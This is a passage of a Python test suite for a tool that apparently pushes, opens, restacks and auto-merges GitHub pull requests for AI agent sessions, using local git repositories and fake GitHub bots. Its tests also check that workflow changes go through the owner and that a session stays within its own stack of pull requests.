    def test_a_checkout_that_rewrote_its_own_branch_is_told_apart_from_one_github_rebased(self):
        self.git(self.work, "switch", "--quiet", "-c", "feat-x")
        good = self.commit("a.txt", "a\n", "feat: a")
        bad = self.commit("FAIL", "x\n", "test: a failing marker")
        self.git(self.work, "push", "--quiet", "-u", "origin", "feat-x")
        self.git(self.work, "reset", "--quiet", "--hard", good)
        self.commit("a.txt", "a2\n", "fix: drop the marker, keep a")
        tracked = workspace.track(workspace.read_local(str(self.work)), "feat-x", bad, "main")
        self.assertEqual((tracked.has_remote, tracked.behind_remote, tracked.rewrote), (False, False, False))
        self.git(self.work, "commit", "--quiet", "--amend", "-m", "fix: keep a, without the marker")
        self.git(self.work, "switch", "--quiet", "-c", "only-mine", good)
        mine = self.commit("c.txt", "c\n", "feat: c, only here")
        self.git(self.work, "switch", "--quiet", "feat-x")
        self.git(self.work, "reset", "--quiet", "--hard", good)
        self.git(self.work, "cherry-pick", "--quiet", bad)
        amended = self.git(self.work, "commit", "--quiet", "--amend", "-m", "test: the marker, reworded") or self.git(self.work, "rev-parse", "HEAD")
        tracked = workspace.track(workspace.read_local(str(self.work)), "feat-x", bad, "main")
        self.assertEqual((tracked.rewrote, [u.subject for u in tracked.unpushed]), (True, []))
        self.assertTrue(mine and amended)

    def test_a_github_rebase_is_told_apart_by_the_base_tip_without_any_reflog_and_the_own_commits_exclude_the_base(self):
        self.git(self.work, "switch", "--quiet", "-c", "feat-x")
        old = self.commit("a.txt", "a\n", "feat: a")
        self.git(self.work, "switch", "--quiet", "main")
        moved = self.commit("m.txt", "m\n", "main moved")
        self.git(self.work, "push", "--quiet", "origin", "main")
        rebased = self.git(self.work, "commit-tree", self.git(self.work, "rev-parse", f"{moved}^{{tree}}"), "-p", moved, "-m", "feat: a, rebased")
        self.git(self.work, "switch", "--quiet", "feat-x")
        self.git(self.work, "fetch", "--quiet", "origin")
        tracked = workspace.track(workspace.read_local(str(self.work)), "feat-x", rebased, "main")
        self.assertEqual((tracked.rewrote, tracked.unpushed), (False, ()))
        self.git(self.work, "rebase", "--quiet", "origin/main")
        fix = self.commit("a.txt", "a2\n", "fix: a")
        tracked = workspace.track(workspace.read_local(str(self.work)), "feat-x", old, "main")
        self.assertEqual((tracked.rewrote, [u.subject for u in tracked.unpushed]), (True, ["fix: a"]))
        self.assertNotIn("main moved", [u.subject for u in tracked.unpushed])
        self.assertTrue(fix)

    def test_restack_replays_a_layer_onto_its_rewritten_base_from_githubs_record_and_pushes_it_with_a_lease(self):
        self.git(self.work, "switch", "--quiet", "-c", "lower")
        old_lower = self.commit("a.txt", "a\n", "lower: a")
        self.git(self.work, "switch", "--quiet", "-c", "upper")
        upper = self.commit("b.txt", "b\n", "upper: b")
        self.git(self.work, "push", "--quiet", "origin", "lower", "upper")
        self.git(self.work, "switch", "--quiet", "lower")
        self.git(self.work, "commit", "--quiet", "--amend", "-m", "lower: a, rebased by GitHub")
        self.git(self.work, "push", "--quiet", "--force", "origin", "lower")
        self.git(self.work, "switch", "--quiet", "main")
        self.git(self.work, "branch", "--quiet", "-D", "lower", "upper")
        pushed = []

        class Bot:
            login = "cychien-land[bot]"

            def base_before(self, number):
                return ("e" * 40, old_lower)

            def push(self, root, branch, head, default_branch, lease=None):
                pushed.append((branch, head, lease))

        found = workspace.read_local(str(self.work))
        line, _ = steward.apply(model.RestackLocal(12, "upper", upper, "lower"), Bot(), found, snap(stack=STACKED, labels=STACKED_LABEL, base="lower", branch="upper"))
        [(branch, head, lease)] = pushed
        self.assertEqual((branch, lease), ("upper", upper))
        self.assertEqual(self.git(self.work, "log", "--format=%s", f"origin/lower..{head}"), "upper: b")
        self.assertIn("rebased https://github.com/cychien/site/pull/12 onto lower locally and pushed it with a lease", line)

    def test_a_phase_built_on_one_github_rebased_is_still_found_by_patch(self):
        self.git(self.work, "switch", "--quiet", "-c", "feat-y")
        self.commit("y.txt", "y\n", "feat: y")
        self.git(self.work, "push", "--quiet", "origin", "feat-y")
        self.git(self.work, "switch", "--quiet", "-c", "feat-z")
        z = self.commit("z.txt", "z\n", "feat: z")
        self.git(self.work, "switch", "--quiet", "main")
        self.commit("m.txt", "m\n", "main moved")
        self.git(self.work, "push", "--quiet", "origin", "main")
        self.git(self.work, "switch", "--quiet", "-c", "y-rebased")
        self.git(self.work, "cherry-pick", "--quiet", "feat-y")
        self.git(self.work, "push", "--quiet", "--force", "origin", "y-rebased:feat-y")
        self.git(self.work, "remote", "set-head", "origin", "main")
        self.assertTrue(github.Bot._contains_by_patch(str(self.work), z, "feat-y"))
        self.assertFalse(github.Bot._contains_by_patch(str(self.work), self.git(self.work, "rev-parse", "main"), "feat-y"))

    def test_a_checkout_follows_a_branch_github_rebased_keeping_its_own_commits(self):
        self.git(self.work, "switch", "--quiet", "-c", "feat-x")
        self.commit("a.txt", "a\n", "feat: a")
        self.git(self.work, "push", "--quiet", "-u", "origin", "feat-x")
        self.git(self.work, "fetch", "--quiet", "origin")
        mine = self.commit("b.txt", "b\n", "fix: b, not pushed yet")
        self.git(self.work, "switch", "--quiet", "-c", "rebased", "main")
        self.commit("m.txt", "m\n", "main moved")
        self.commit("a.txt", "a\n", "feat: a, rebased")
        self.git(self.work, "push", "--quiet", "--force", "origin", "rebased:feat-x")
        rebased = self.git(self.work, "rev-parse", "HEAD")
        self.git(self.work, "switch", "--quiet", "feat-x")
        self.assertIsNone(workspace.sync_rewritten(workspace.read_local(str(self.work)), "feat-x", rebased, "main"))
        self.assertEqual(self.git(self.work, "log", "--format=%s", "-3"), "fix: b, not pushed yet\nfeat: a, rebased\nmain moved")
        self.assertNotEqual(self.git(self.work, "rev-parse", "HEAD"), mine)

    def test_fast_forward_moves_the_default_branch_where_it_is_checked_out_and_pushes_only_when_told(self):
        self.git(self.work, "worktree", "add", "--quiet", "-b", "feat-x", str(self.tmp / "wt"))
        wt = self.tmp / "wt"
        (wt / "a.txt").write_text("a\n")
        self.git(wt, "add", "a.txt")
        self.git(wt, "commit", "--quiet", "-m", "feat: a")
        head = self.git(wt, "rev-parse", "HEAD")
        before = self.git(self.origin, "rev-parse", "main")
        workspace.fast_forward_default(workspace.read_local(str(wt)), push=False)
        self.assertEqual((self.git(self.work, "rev-parse", "HEAD"), self.git(self.origin, "rev-parse", "main")), (head, before))
        workspace.fast_forward_default(workspace.read_local(str(wt)), push=True)
        self.assertEqual(self.git(self.origin, "rev-parse", "main"), head)
        self.git(self.work, "switch", "--quiet", "-c", "other", before)
        (self.work / "b.txt").write_text("b\n")
        self.git(self.work, "add", "b.txt")
        self.git(self.work, "commit", "--quiet", "-m", "feat: b")
        with self.assertRaisesRegex(workspace.WorkspaceError, "is not a fast-forward of origin/main"):
            workspace.fast_forward_default(workspace.read_local(str(self.work)), push=True)


class WorkflowPush(GitRepos):
    """`next` pushes a branch that changes a workflow, which GitHub refuses the bot, with the owner's git only while every
    workflow it changes is the deletion of one an installed skill retired."""

    class Bot:
        login = "cychien-land[bot]"
        repo = SITE

        def __init__(self):
            self.pushed = []

        def push(self, root, branch, head, default_branch, lease=None):
            self.pushed.append((branch, head))

    RETIRED = ".github/workflows/land-preview.yml"

    def setUp(self):
        super().setUp()
        self.by_owner = []
        patcher = unittest.mock.patch.object(github.UserHands, "push", lambda hands, root, branch, head, default, lease=None:
                                             self.by_owner.append((hands.repo, branch, head)))
        patcher.start()
        self.addCleanup(patcher.stop)

    def on_main(self, *paths):
        for path in paths:
            self.commit(path, "name: x\non: push\n", f"ci: add {path}")
        self.git(self.work, "push", "--quiet", "origin", "main")

    def on_feat(self):
        self.git(self.work, "switch", "--quiet", "-c", "feat")

    def delete(self, path):
        self.git(self.work, "rm", "--quiet", path)
        self.git(self.work, "commit", "--quiet", "-m", f"ci: drop {path}")
        return self.git(self.work, "rev-parse", "HEAD")

    def push(self, head):
        bot = self.Bot()
        local = workspace.Local(root=str(self.work), repo=SITE, branch="feat", head=head, default_branch="main", dirty=False,
                                ahead=(), config=SITE_CONFIG)
        return bot, steward.push(bot, local, "feat", head)

    def refused(self, head):
        with self.assertRaises(steward.StewardError) as raised:
            self.push(head)
        self.assertEqual(self.by_owner, [])
        return str(raised.exception)

    def test_the_installed_make_preview_retires_the_fly_workflow(self):
        self.assertEqual(siblings.retired_workflows(), frozenset({self.RETIRED}))

    def test_a_branch_without_a_workflow_goes_out_as_the_bot(self):
        self.on_feat()
        head = self.commit("src/app.py", "x\n", "feat(app): add x")
        bot, pusher = self.push(head)
        self.assertEqual((bot.pushed, self.by_owner, pusher), ([("feat", head)], [], "cychien-land[bot]"))

    def test_deleting_the_retired_workflow_goes_out_with_the_owners_git(self):
        self.on_main(self.RETIRED)
        self.on_feat()
        self.commit(".preview/app.json", '{"version": 2}\n', "chore(preview): move to the Sprite")
        head = self.delete(self.RETIRED)
        bot, pusher = self.push(head)
        self.assertEqual((bot.pushed, self.by_owner), ([], [(SITE, "feat", head)]))
        self.assertEqual(pusher, "the owner's git, since the only workflows it changes are deletions of ones a skill retired")

    def test_adding_the_retired_workflow_waits_for_the_owner(self):
        self.on_feat()
        head = self.commit(self.RETIRED, "name: land-preview\n", "ci: add previews")
        self.assertEqual(self.refused(head), "feat changes .github/workflows/land-preview.yml, which the bot may not push and no "
                         "installed skill retired: the owner pushes it by typing `! git push origin feat` here, then run next")

    def test_editing_the_retired_workflow_waits_for_the_owner(self):
        self.on_main(self.RETIRED)
        self.on_feat()
        head = self.commit(self.RETIRED, "name: x\non: push\n# tweak\n", "ci: tweak previews")
        self.assertIn("feat changes .github/workflows/land-preview.yml, which", self.refused(head))

    def test_deleting_another_workflow_waits_for_the_owner(self):
        self.on_main(self.RETIRED, ".github/workflows/ci.yml")
        self.on_feat()
        self.delete(self.RETIRED)
        head = self.delete(".github/workflows/ci.yml")
        self.assertEqual(self.refused(head), "feat changes .github/workflows/ci.yml, which the bot may not push and no installed "
                         "skill retired: the owner pushes it by typing `! git push origin feat` here, then run next")

    def test_a_workflow_an_earlier_commit_touched_counts_by_what_the_head_holds(self):
        self.on_main(self.RETIRED)
        self.on_feat()
        self.commit(".github/workflows/leak.yml", "on: push\n", "ci: add leak")
        self.delete(".github/workflows/leak.yml")
        head = self.delete(self.RETIRED)
        bot, _ = self.push(head)
        self.assertEqual((bot.pushed, self.by_owner), ([], [(SITE, "feat", head)]))

    def test_a_workflow_origin_already_holds_goes_out_as_the_bot(self):
        self.on_feat()
        self.commit(".github/workflows/ci.yml", "on: push\n", "ci: add ci")
        self.git(self.work, "push", "--quiet", "origin", "feat")
        head = self.commit("src/app.py", "x\n", "feat(app): add x")
        bot, _ = self.push(head)
        self.assertEqual((bot.pushed, self.by_owner), ([("feat", head)], []))


class RetiredWorkflows(unittest.TestCase):
    def test_the_list_skips_comments_and_blank_lines_and_is_empty_without_the_skill(self):
        with tempfile.TemporaryDirectory() as tmp:
            scripts = pathlib.Path(tmp) / "make-preview" / "scripts"
            scripts.mkdir(parents=True)
            (scripts.parent / "assets").mkdir()
            (scripts.parent / "assets" / "retired-workflows").write_text(
                "# why\n\n.github/workflows/a.yml\n  .github/workflows/b.yml  \n  # indented\n")
            with unittest.mock.patch.object(siblings, "scripts_of", lambda skill, marker: scripts):
                self.assertEqual(siblings.retired_workflows(), frozenset({".github/workflows/a.yml", ".github/workflows/b.yml"}))
            (scripts.parent / "assets" / "retired-workflows").unlink()
            with unittest.mock.patch.object(siblings, "scripts_of", lambda skill, marker: scripts):
                self.assertEqual(siblings.retired_workflows(), frozenset())
        with unittest.mock.patch.object(siblings, "scripts_of", lambda skill, marker: None):
            self.assertEqual(siblings.retired_workflows(), frozenset())


class FakeGitHub:
    """A bot over one fake pull request whose checks stay pending: enough for `advance` to open, arm, and wait."""

    login = "cychien-land[bot]"

    def __init__(self, repo):
        self.repo, self.calls, self.pr = repo, [], None

    def find(self, branch):
        return github.Found(self.pr, model.PRState.OPEN, self.head) if self.pr else None

    def open_under(self, root, head, branch):
        return None

    def push(self, cwd, branch, head, default, lease=None):
        self.calls.append(("push", branch, head))
        self.head, self.branch = head, branch

    def open(self, branch, base, title, body):
        self.calls.append(("open", branch, base, title))
        self.pr, self.armed, self.title, self.body = model.PRRef(self.repo, 12), False, title, body
        return github.Opened(self.pr, True)

    def edit(self, number, title=None, body=None):
        self.calls.append(("edit", number))
        self.title, self.body = title or self.title, body if body is not None else self.body

    def arm(self, number, head, merge_if_clean):
        self.calls.append(("arm", number, head))
        self.armed = True

    def snapshot(self, number, required):
        opened = {"title": self.title, "body": self.body} if getattr(self, "body", None) is not None else {}
        return snap(head=self.head, branch=self.branch, armed=self.armed, checks=checks(test="pending"), **opened)


class CleanGitHub(FakeGitHub):
    """A bot over one fake pull request whose checks all passed: GitHub could merge it right now, so arming merges it."""

    def arm(self, number, head, merge_if_clean):
        self.calls.append(("arm", number, head, merge_if_clean))
        self.merged = True
        return "merged"

    def snapshot(self, number, required):
        merged = getattr(self, "merged", False)
        return snap(head=self.head, branch=self.branch, armed=False, state=model.PRState.MERGED if merged else model.PRState.OPEN)


class ReadyGitHub(FakeGitHub):
    """A bot over one fake pull request whose checks all passed once armed, and whose auto-merge does not fire: GitHub
    merges it only when asked, or refuses when `refusal` says why."""

    def __init__(self, repo, refusal=None):
        super().__init__(repo)
        self.refusal, self.merged = refusal, False

    def merge(self, number, head):
        self.calls.append(("merge", number, head))
        self.merged = self.refusal is None
        return self.refusal

    def snapshot(self, number, required):
        opened = {"title": self.title, "body": self.body} if getattr(self, "body", None) is not None else {}
        return snap(head=self.head, branch=self.branch, armed=self.armed, state=model.PRState.MERGED if self.merged else model.PRState.OPEN,
                    **opened)


class StackGitHub:
    """A bot over the PRs this test opens: #12 on feat-x, then the layer above it."""

    login = "cychien-land[bot]"

    def __init__(self, repo):
        self.repo, self.calls, self.prs, self.stacked = repo, [], {}, set()

    def find(self, branch):
        for number, pr in self.prs.items():
            if pr["branch"] == branch:
                return github.Found(model.PRRef(self.repo, number), model.PRState.OPEN, pr["head"], self.login)
        return None

    def open_under(self, root, head, branch):
        for number, pr in self.prs.items():
            known = [c for c in (pr["head"], *pr["commits"]) if subprocess.run(["git", "-C", root, "cat-file", "-e", c], capture_output=True).returncode == 0]
            if pr["branch"] != branch and any(workspace.is_ancestor(root, c, head) for c in known):
                return model.PRRef(self.repo, number)
        return None

    def push(self, cwd, branch, head, default, lease=None):
        self.calls.append(("push", branch, head))
        self.pushed = (branch, head)

    def open(self, branch, base, title, body):
        number = 12 + len(self.prs)
        self.calls.append(("open", number, branch, base))
        self.prs[number] = {"branch": branch, "head": self.pushed[1], "base": base, "armed": False, "title": title, "body": body,
                            "commits": [self.pushed[1]]}
        return github.Opened(model.PRRef(self.repo, number), True)

    def merge(self, number, head):
        self.calls.append(("merge", number, head))
        return "GitHub's auto-merge merges it"

    def arm(self, number, head, merge_if_clean):
        self.calls.append(("arm", number))
        self.prs[number]["armed"] = True

    def link_stack(self, below, above):
        self.calls.append(("link", below, above))
        self.stacked |= {below, above}

    def label(self, number, add=(), remove=()):
        self.calls.append(("label", number, add))
        self.prs[number]["labels"] = (set(self.prs[number].get("labels", ())) | set(add)) - set(remove)

    def failed_log(self, check, limit=4000):
        return ""

    def edit(self, number, title=None, body=None):
        self.calls.append(("edit", number))
        self.prs[number].update({k: v for k, v in (("title", title), ("body", body)) if v is not None})

    def snapshot(self, number, required):
        pr = self.prs[number]
        layers = tuple(model.StackLayer(i, n, self.prs[n]["branch"], self.prs[n]["head"], model.PRState.OPEN, self.login)
                       for i, n in enumerate(sorted(self.stacked), 1))
        stack = model.Stack(7, [l.number for l in layers].index(number) + 1, "main", layers) if number in self.stacked else None
        return snap(ref=model.PRRef(self.repo, number), head=pr["head"], branch=pr["branch"], base=pr["base"], armed=pr["armed"],
                    checks=checks(test=pr.get("test", "pending")), stack=stack, title=pr["title"], body=pr["body"],
                    labels=frozenset(pr.get("labels", ())))


class CrossReview(GitRepos):
    """What the cross-family review of land-stacks found in stacked layers' history and in which PR next acts on."""

    def test_a_colleagues_commit_on_a_layer_this_checkout_rebased_is_synced_never_pushed_over(self):
        self.git(self.work, "switch", "--quiet", "-c", "lower")
        old_lower = self.commit("a.txt", "a\n", "lower: a")
        self.git(self.work, "switch", "--quiet", "-c", "upper")
        self.commit("b.txt", "b\n", "upper: b")
        self.git(self.work, "push", "--quiet", "origin", "lower", "upper")
        tree = self.git(self.work, "rev-parse", "upper^{tree}")
        theirs = self.git(self.work, "commit-tree", tree, "-p", "upper", "-m", "fix: a colleague's suggestion")
        self.git(self.work, "push", "--quiet", "origin", f"{theirs}:refs/heads/upper")
        self.git(self.work, "switch", "--quiet", "lower")
        self.git(self.work, "commit", "--quiet", "--amend", "-m", "lower: a, reworded")
        self.git(self.work, "push", "--quiet", "--force", "origin", "lower")
        self.git(self.work, "switch", "--quiet", "upper")
        self.git(self.work, "rebase", "--quiet", "--onto", "origin/lower", old_lower)
        tracked = workspace.track(workspace.read_local(str(self.work)), "upper", theirs, "lower")
        self.assertEqual((tracked.has_remote, tracked.rewrote), (False, False))

    def test_a_rewritten_lower_layers_old_commits_are_never_replayed_as_the_upper_layers_own(self):
        self.git(self.work, "switch", "--quiet", "-c", "lower")
        self.commit("F.txt", "dropped later\n", "lower: add F")
        self.git(self.work, "switch", "--quiet", "-c", "upper")
        self.commit("b.txt", "b\n", "upper: b")
        self.git(self.work, "push", "--quiet", "origin", "lower", "upper")
        old_upper = self.git(self.work, "rev-parse", "upper")
        main_tree = self.git(self.work, "rev-parse", "main^{tree}")
        new_lower = self.git(self.work, "commit-tree", main_tree, "-p", "main", "-m", "lower: without F")
        self.git(self.work, "push", "--quiet", "--force", "origin", f"{new_lower}:refs/heads/lower")
        self.git(self.work, "switch", "--quiet", "--detach", new_lower)
        self.git(self.work, "cherry-pick", "--quiet", old_upper)
        restacked = self.git(self.work, "rev-parse", "HEAD")
        self.git(self.work, "push", "--quiet", "--force", "origin", f"{restacked}:refs/heads/upper")
        self.git(self.work, "switch", "--quiet", "upper")
        self.assertIsNone(workspace.sync_rewritten(workspace.read_local(str(self.work)), "upper", restacked, "lower"))
        self.assertEqual((self.git(self.work, "rev-parse", "HEAD"), (self.work / "F.txt").exists()), (restacked, False))

    def test_a_rebase_onto_the_rewritten_base_that_resolved_a_conflict_is_this_checkouts_rewrite(self):
        self.git(self.work, "switch", "--quiet", "-c", "lower")
        old_lower = self.commit("a.txt", "lower\n", "lower: a")
        self.git(self.work, "switch", "--quiet", "-c", "upper")
        self.commit("a.txt", "upper\n", "upper: a")
        self.git(self.work, "push", "--quiet", "origin", "lower", "upper")
        remote_upper = self.git(self.work, "rev-parse", "upper")
        self.git(self.work, "switch", "--quiet", "lower")
        self.git(self.work, "reset", "--quiet", "--hard", "main")
        self.commit("a.txt", "lower, rewritten\n", "lower: a, rewritten")
        self.git(self.work, "push", "--quiet", "--force", "origin", "lower")
        self.git(self.work, "switch", "--quiet", "upper")
        conflict = subprocess.run(["git", "-C", str(self.work), "rebase", "--quiet", "--onto", "origin/lower", old_lower], capture_output=True)
        self.assertNotEqual(conflict.returncode, 0)
        (self.work / "a.txt").write_text("upper, on the rewritten lower\n")
        self.git(self.work, "add", "a.txt")
        subprocess.run(["git", "-C", str(self.work), "-c", "core.editor=true", "rebase", "--continue"], check=True, capture_output=True)
        tracked = workspace.track(workspace.read_local(str(self.work)), "upper", remote_upper, "lower")
        self.assertEqual((tracked.rewrote, [u.subject for u in tracked.unpushed]), (True, ["upper: a"]))

    def test_a_clone_that_never_saw_the_old_base_replays_nothing_of_it_with_githubs_record(self):
        self.git(self.work, "switch", "--quiet", "-c", "lower")
        old_lower = self.commit("F.txt", "dropped later\n", "lower: add F")
        self.git(self.work, "switch", "--quiet", "-c", "upper")
        old_upper = self.commit("b.txt", "b\n", "upper: b")
        self.git(self.work, "push", "--quiet", "origin", "lower", "upper")
        new_lower = self.git(self.work, "commit-tree", self.git(self.work, "rev-parse", "main^{tree}"), "-p", "main", "-m", "lower: without F")
        self.git(self.work, "push", "--quiet", "--force", "origin", f"{new_lower}:refs/heads/lower")
        fresh = self.tmp / "fresh"
        self.git(self.tmp, "clone", "--quiet", str(self.origin), str(fresh))
        self.git(fresh, "switch", "--quiet", "upper")
        self.git(self.work, "switch", "--quiet", "--detach", new_lower)
        self.git(self.work, "cherry-pick", "--quiet", old_upper)
        restacked = self.git(self.work, "rev-parse", "HEAD")
        self.git(self.work, "push", "--quiet", "--force", "origin", f"{restacked}:refs/heads/upper")
        self.assertIsNone(workspace.sync_rewritten(workspace.read_local(str(fresh)), "upper", restacked, "lower", (old_lower,)))
        self.assertEqual((self.git(fresh, "rev-parse", "HEAD"), (fresh / "F.txt").exists()), (restacked, False))

    def stacked(self, bot, failing):
        self.git(self.work, "switch", "--quiet", "-c", "feat-x")
        x = self.commit("src/x.py", "x\n", "feat: x")
        self.git(self.work, "switch", "--quiet", "-c", "feat-y")
        y = self.commit("src/y.py", "y\n", "feat: y")
        self.git(self.work, "push", "--quiet", "origin", "feat-x", "feat-y")
        pr = {"armed": True, "title": "t", "body": "## Scope\n\nx\n", "commits": [], "labels": {model.LABEL_STACKED}}
        bot.prs = {12: {**pr, "branch": "feat-x", "head": x, "base": "main", "test": "failed" if 12 in failing else "passed"},
                   13: {**pr, "branch": "feat-y", "head": y, "base": "feat-x", "test": "failed" if 13 in failing else "passed"}}
        bot.stacked = {12, 13}

    def test_a_red_layer_below_a_red_layer_is_fixed_first(self):
        bot = StackGitHub(SITE)
        self.stacked(bot, {12, 13})
        result = steward.advance(str(self.work), steward.Request(pr=model.PRRef(SITE, 13)), ("claude", "s1"), make_bot=lambda repo: bot)
        self.assertEqual((result.snap.ref.number, type(result.plan.instruction)), (12, model.Fix))

    def test_a_title_on_a_branch_with_its_own_open_pull_request_lands_that_one_and_never_edits_the_sessions(self):
        bot = StackGitHub(SITE)
        self.stacked(bot, set())
        bot.stacked = set()
        bot.prs[13]["base"] = "main"
        mode.bind("claude", "s1", REF, model.PRClass.PENDING)
        steward.advance(str(self.work), steward.Request(title="feat: y, retitled", body="## Scope\n\ny\n"), ("claude", "s1"),
                        make_bot=lambda repo: bot)
        self.assertEqual((bot.prs[12]["title"], bot.prs[13]["title"]), ("t", "feat: y, retitled"))
        self.assertEqual(mode.load("claude", "s1").pr, model.PRRef(SITE, 13))

    def test_a_runner_session_never_links_a_pull_request_outside_its_stack(self):
        bot = StackGitHub(SITE)
        self.stacked(bot, set())
        bot.stacked = set()
        mode.start_runner("claude", "r1", model.PRRef(SITE, 13), (model.PRRef(SITE, 13),))
        steward.advance(str(self.work), steward.Request(pr=model.PRRef(SITE, 13)), ("claude", "r1"), make_bot=lambda repo: bot)
        self.assertEqual([c for c in bot.calls if c[0] in ("link", "push")], [])


class Advance(GitRepos):
    def test_a_runner_session_lands_nothing_outside_its_stack_whatever_branch_it_stands_on(self):
        self.git(self.work, "switch", "--quiet", "-c", "other")
        self.commit("src/app.py", "o\n", "feat(app): other")
        pr = {"head": "1" * 40, "base": "main", "armed": True, "title": "t", "body": "b", "commits": []}

        class Merged(StackGitHub):
            def snapshot(self, number, required):
                found = super().snapshot(number, required)
                return dataclasses.replace(found, state=model.PRState.MERGED) if number == 12 else found

        for bot, session in ((StackGitHub(SITE), "r1"), (Merged(SITE), "r2")):
            bot.prs = {12: {**pr, "branch": "feat-x"}, 13: {**pr, "branch": "other"}}
            mode.start_runner("claude", session, REF, (REF,))
            if session == "r1":
                mode.finish("claude", session, model.Outcome.MERGED, REF)
            with self.assertRaisesRegex(steward.StewardError, "cychien/site#13 is not its to land"):
                steward.advance(str(self.work), steward.Request(), ("claude", session), make_bot=lambda repo: bot)
            self.assertEqual([c for c in bot.calls if c[0] == "push"], [])

    def test_a_landing_of_this_session_in_another_repository_leaves_this_checkouts_work_its_own(self):
        elsewhere = model.PRRef(model.Repo("cychien", "land-sandbox"), 119)
        mode.bind("claude", "s1", elsewhere, model.PRClass.HELD)
        self.git(self.work, "switch", "--quiet", "-c", "feat-x")
        head = self.commit("src/app.py", "x\n", "feat(app): add x")
        fake = FakeGitHub(SITE)
        steward.advance(str(self.work), steward.Request(title="feat(app): add x", body="## Scope\n\nx\n"), ("claude", "s1"), make_bot=lambda repo: fake)
        self.assertEqual(fake.calls[:2], [("push", "feat-x", head), ("open", "feat-x", "main", "feat(app): add x")])
        with self.assertRaisesRegex(steward.StewardError, "cychien/land-sandbox#119 is not in cychien/site"):
            steward.advance(str(self.work), steward.Request(pr=elsewhere), ("claude", "s1"), make_bot=lambda repo: fake)

    def test_next_pushes_opens_arms_and_hands_back_the_watch_line_then_a_second_run_changes_nothing(self):
        self.git(self.work, "switch", "--quiet", "-c", "feat-x")
        head = self.commit("src/app.py", "x\n", "feat(app): add x")
        fake = FakeGitHub(SITE)
        request = steward.Request(title="feat(app): add x", body="## Scope\n\nx\n")
        result = steward.advance(str(self.work), request, ("claude", "s1"), make_bot=lambda repo: fake)
        self.assertEqual(fake.calls, [("push", "feat-x", head), ("open", "feat-x", "main", "feat(app): add x"), ("arm", 12, head)])
        self.assertEqual(result.did, [f"pushed feat-x at {head[:12]} as cychien-land[bot]", "opened https://github.com/cychien/site/pull/12",
                                      f"armed squash auto-merge for {head[:12]}"])
        self.assertIsInstance(result.plan.instruction, model.Wait)
        self.assertEqual(mode.load("claude", "s1"), model.Mode(pr=REF, cls=model.PRClass.PENDING))
        again = steward.advance(str(self.work), steward.Request(), ("claude", "s1"), make_bot=lambda repo: fake)
        self.assertEqual((again.did, again.plan.instruction), ([], result.plan.instruction))
        self.assertEqual(len(fake.calls), 3)
        rendered = steward.render(again).split("\n")
        self.assertEqual(rendered[:2], ["https://github.com/cychien/site/pull/12 is pending (0 of 2 fix rounds used).",
                                        "Waiting: required checks are still running. Start this in the background, exactly as printed:"])
        self.assertEqual(rendered[2:], [f"  {result.plan.instruction.sentinel}", "When it exits, run next again."])
        (self.tmp / "box").mkdir()
        (self.tmp / "box" / "config.json").write_text("{}")
        (self.tmp / "land").mkdir(exist_ok=True)
        (self.tmp / "land" / "runner.json").write_text(json.dumps({"relay": "https://relay.example", "repos": {"cychien/site": "/w"}}))
        self.assertEqual(steward.render(again).split("\n")[1:], [
            "Waiting: required checks are still running. The land relay watches it on this Sprite, so end the turn: its merge "
            "resumes this session, and a red check, a conflict, or a comment goes to the runner's agent."])

    def test_a_ready_pull_request_whose_auto_merge_does_not_fire_is_asked_to_merge_once(self):
        self.git(self.work, "switch", "--quiet", "-c", "feat-x")
        head = self.commit("src/app.py", "x\n", "feat(app): add x")
        request = steward.Request(title="feat(app): add x", body="## Scope\n\nx\n")
        fake = ReadyGitHub(SITE)
        result = steward.advance(str(self.work), request, ("claude", "s1"), make_bot=lambda repo: fake)
        self.assertEqual([c for c in fake.calls if c[0] == "merge"], [("merge", 12, head)])
        self.assertIn(f"merged {head[:12]} (squash): every check had passed and GitHub's auto-merge had not fired", result.did)
        self.assertEqual(result.plan.instruction.outcome, model.Outcome.MERGED)
        self.git(self.work, "switch", "--quiet", "-c", "feat-y")
        head = self.commit("src/app.py", "y\n", "feat(app): add y")
        refused = ReadyGitHub(SITE, refusal="Base branch was modified")
        result = steward.advance(str(self.work), steward.Request(title="feat(app): add y", body="## Scope\n\ny\n"), ("claude", "s2"),
                                 make_bot=lambda repo: refused)
        self.assertEqual([c for c in refused.calls if c[0] == "merge"], [("merge", 12, head)], "asked once in a call")
        self.assertIn(f"GitHub did not merge {head[:12]} yet (Base branch was modified); its auto-merge stays armed", result.did)
        self.assertIsInstance(result.plan.instruction, model.Wait)

    def test_the_next_phase_built_on_the_sessions_landing_opens_as_the_layer_above_and_never_edits_it(self):
        self.git(self.work, "switch", "--quiet", "-c", "feat-x")
        self.commit("src/app.py", "x\n", "feat(app): add x")
        fake = StackGitHub(SITE)
        steward.advance(str(self.work), steward.Request(title="feat(app): add x", body="## Scope\n\nx\n"), ("claude", "s1"), make_bot=lambda repo: fake)
        self.git(self.work, "switch", "--quiet", "-c", "feat-y")
        head = self.commit("src/app.py", "y\n", "feat(app): add y")
        result = steward.advance(str(self.work), steward.Request(title="feat(app): add y", body="## Scope\n\ny\n"), ("claude", "s1"),
                                 make_bot=lambda repo: fake)
        self.assertEqual(fake.calls[3:7], [("push", "feat-y", head), ("open", 13, "feat-y", "feat-x"), ("link", 12, 13),
                                           ("label", 13, (model.LABEL_STACKED,))])
        self.assertNotIn(("edit", 12), fake.calls)
        self.assertIn("feat-y is new work beside https://github.com/cychien/site/pull/12, this session's landing: it opens as its own pull request", result.did)
        self.assertEqual(mode.load("claude", "s1").pr, model.PRRef(SITE, 13))

    def test_new_work_opens_as_its_own_layer_even_after_github_moved_the_landings_head_and_a_red_layer_below_keeps_its_text(self):
        self.git(self.work, "switch", "--quiet", "-c", "feat-x")
        self.commit("src/app.py", "x\n", "feat(app): add x")
        fake = StackGitHub(SITE)
        steward.advance(str(self.work), steward.Request(title="feat(app): add x", body="## Scope\n\nx\n"), ("claude", "s1"), make_bot=lambda repo: fake)
        x = self.git(self.work, "rev-parse", "feat-x")
        fake.prs[12]["head"] = self.git(self.work, "commit-tree", self.git(self.work, "rev-parse", f"{x}^{{tree}}"), "-p", x, "-m", "Merge main into feat-x")
        self.git(self.work, "switch", "--quiet", "-c", "feat-y")
        self.commit("src/app.py", "y\n", "feat(app): add y")
        steward.advance(str(self.work), steward.Request(title="feat(app): add y", body="## Scope\n\ny\n"), ("claude", "s1"), make_bot=lambda repo: fake)
        self.assertIn(("open", 13, "feat-y", "feat-x"), fake.calls)
        fake.prs[12]["test"] = "failed"
        steward.advance(str(self.work), steward.Request(title="feat(app): add y", body="## Scope\n\ny\n"), ("claude", "s1"), make_bot=lambda repo: fake)
        self.assertNotIn(("edit", 12), fake.calls)
